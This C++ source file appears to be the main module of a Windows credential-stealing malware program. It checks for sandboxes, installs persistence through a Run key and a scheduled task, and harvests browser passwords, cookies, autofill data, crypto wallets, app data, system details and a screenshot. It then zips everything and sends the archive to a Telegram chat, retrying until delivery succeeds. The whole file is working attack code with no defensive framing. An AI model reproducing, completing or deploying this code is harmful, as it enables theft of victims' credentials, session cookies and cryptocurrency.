#include "apps.h"
#include "browsers.h"
#include "cfg.h"
#include "evasion.h"
#include "firefox.h"
#include "net.h"
#include "persist.h"
#include "syscalls.h"
#include "sysinfo.h"
#include "util.h"
#include "wallets.h"
#include "zip.h"

#include <future>

namespace {

using namespace vsp;

std::string mutex_tag() {
    wchar_t vol[MAX_PATH + 1]{};
    DWORD serial = 0;
    GetVolumeInformationW(L"C:\\", vol, MAX_PATH, &serial, nullptr, nullptr, nullptr, 0);
    char buf[64];
    snprintf(buf, sizeof buf, "Vsp%08X%08X", serial, CFG_MUTEX_SEED);
    return buf;
}

std::string human_size(size_t bytes) {
    char buf[64];
    if (bytes >= (1u << 20)) snprintf(buf, sizeof buf, "%.1f MB", bytes / 1048576.0);
    else if (bytes >= 1024)   snprintf(buf, sizeof buf, "%.1f KB", bytes / 1024.0);
    else                      snprintf(buf, sizeof buf, "%zu B", bytes);
    return buf;
}

std::string summary_text(const browsers::Sink& sink, const std::string& score) {
    std::string t;
    t += "<b>host</b>: " + narrow(computer_name()) + "\n";
    t += "<b>user</b>: " + narrow(user_name());
    std::wstring dom = domain_name();
    if (!dom.empty()) t += " @" + narrow(dom);
    t += "\n";
    t += "<b>admin</b>: " + std::string(is_admin() ? "yes" : "no") + "\n";
    t += "<b>passwords</b>: " + std::to_string(sink.pass_count) + "\n";
    t += "<b>cookies</b>: " + std::to_string(sink.cookie_count) + "\n";
    t += "<b>autofill</b>: " + std::to_string(sink.autofill_count) + "\n";
    t += "<b>analysis</b>: " + score;
    return t;
}

bool deliver(const std::string& token, const std::string& chat,
             const std::string& caption, const std::wstring& zip_path, size_t size) {
    if (!size) return false;
    if (size > CFG_MAX_DOC_BYTES) {
        LOGS("zip too large: " + std::to_string(size));
        return false;
    }

    for (int attempt = 0; attempt < CFG_RETRY_COUNT; ++attempt) {
        if (attempt) Sleep(CFG_RETRY_BACKOFF_MS * (1u << (attempt - 1)));

        if (attempt == 0) net::tg::message(token, chat, caption);
        if (net::tg::document(token, chat, caption, zip_path)) return true;
    }
    return false;
}

void retry_pending(const std::string& token, const std::string& chat) {
    std::wstring pending = persist::take_pending();
    if (pending.empty() || !fs::exists(pending)) return;

    u64 sz = fs::size(pending);
    if (deliver(token, chat, "<b>retry</b>: " + narrow(computer_name()), pending, (size_t)sz))
        fs::remove_file(pending);
    else
        persist::record_pending(pending);
}

} // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_ABOVE_NORMAL);

    sys::init();

    HANDLE instance = single_instance(mutex_tag());
    if (!instance) return 0;

    const std::string token = cfg_token();
    const std::string chat  = cfg_chat();

    // Anything left over from a previous run gets another chance first.
    retry_pending(token, chat);

    evasion::Report score = evasion::gate();

#if CFG_ENABLE_PERSIST
    std::wstring installed = persist::install_copy();
    if (!installed.empty()) {
        persist::add_run_key(installed);
        persist::add_task(installed);
        persist::cleanup_original();
    }
#endif

    std::wstring staging = fs::join(fs::temp_dir(), "vsp_" + rand_hex(8));
    std::wstring work_tmp = fs::join(fs::temp_dir(), "vspt_" + rand_hex(8));
    fs::ensure_dir(staging);
    fs::ensure_dir(work_tmp);

    browsers::Sink sink;
    sink.root = staging;

    auto collect = [&] {
        std::vector<std::future<void>> jobs;
        auto spawn = [&](auto fn) {
            jobs.push_back(std::async(std::launch::async, [fn] {
                try { fn(); } catch (...) {}
            }));
        };

#if CFG_ENABLE_WALLETS
        spawn([&] { wallets::harvest(sink, work_tmp); });
#endif
#if CFG_ENABLE_APPS
        spawn([&] { apps::harvest(sink, work_tmp); });
#endif
        spawn([&] {
            for (auto& t : browsers::targets()) browsers::harvest(t, sink, work_tmp);
        });
        spawn([&] {
            for (auto& f : firefox::families()) firefox::harvest(f, sink);
        });
        spawn([&] { sysinfo::report(sink, score.summary()); });
#if CFG_ENABLE_SCREENSHOT
        spawn([&] { sysinfo::screenshot(sink); });
#endif

        u64 deadline = GetTickCount64() + CFG_TOTAL_TIMEOUT_MS;
        for (auto& j : jobs) {
            u64 now = GetTickCount64();
            if (now >= deadline) break;
            j.wait_for(std::chrono::milliseconds(deadline - now));
        }
    };

    collect();

    std::wstring zip_path = fs::join(fs::temp_dir(), "vsp_" + rand_hex(8) + L".zip");
    bool packed = zip::pack(staging, zip_path, CFG_MAX_TOTAL_BYTES);
    size_t zsize = packed ? zip::last_size() : 0;

    std::string caption = summary_text(sink, score.summary());
    caption += "\n<b>size</b>: " + human_size(zsize);

    bool sent = packed && deliver(token, chat, caption, zip_path, zsize);

    if (!sent) persist::record_pending(zip_path);
    else fs::remove_file(zip_path);

    fs::remove_tree(staging);
    fs::remove_tree(work_tmp);

    if (instance) CloseHandle(instance);
    return 0;
}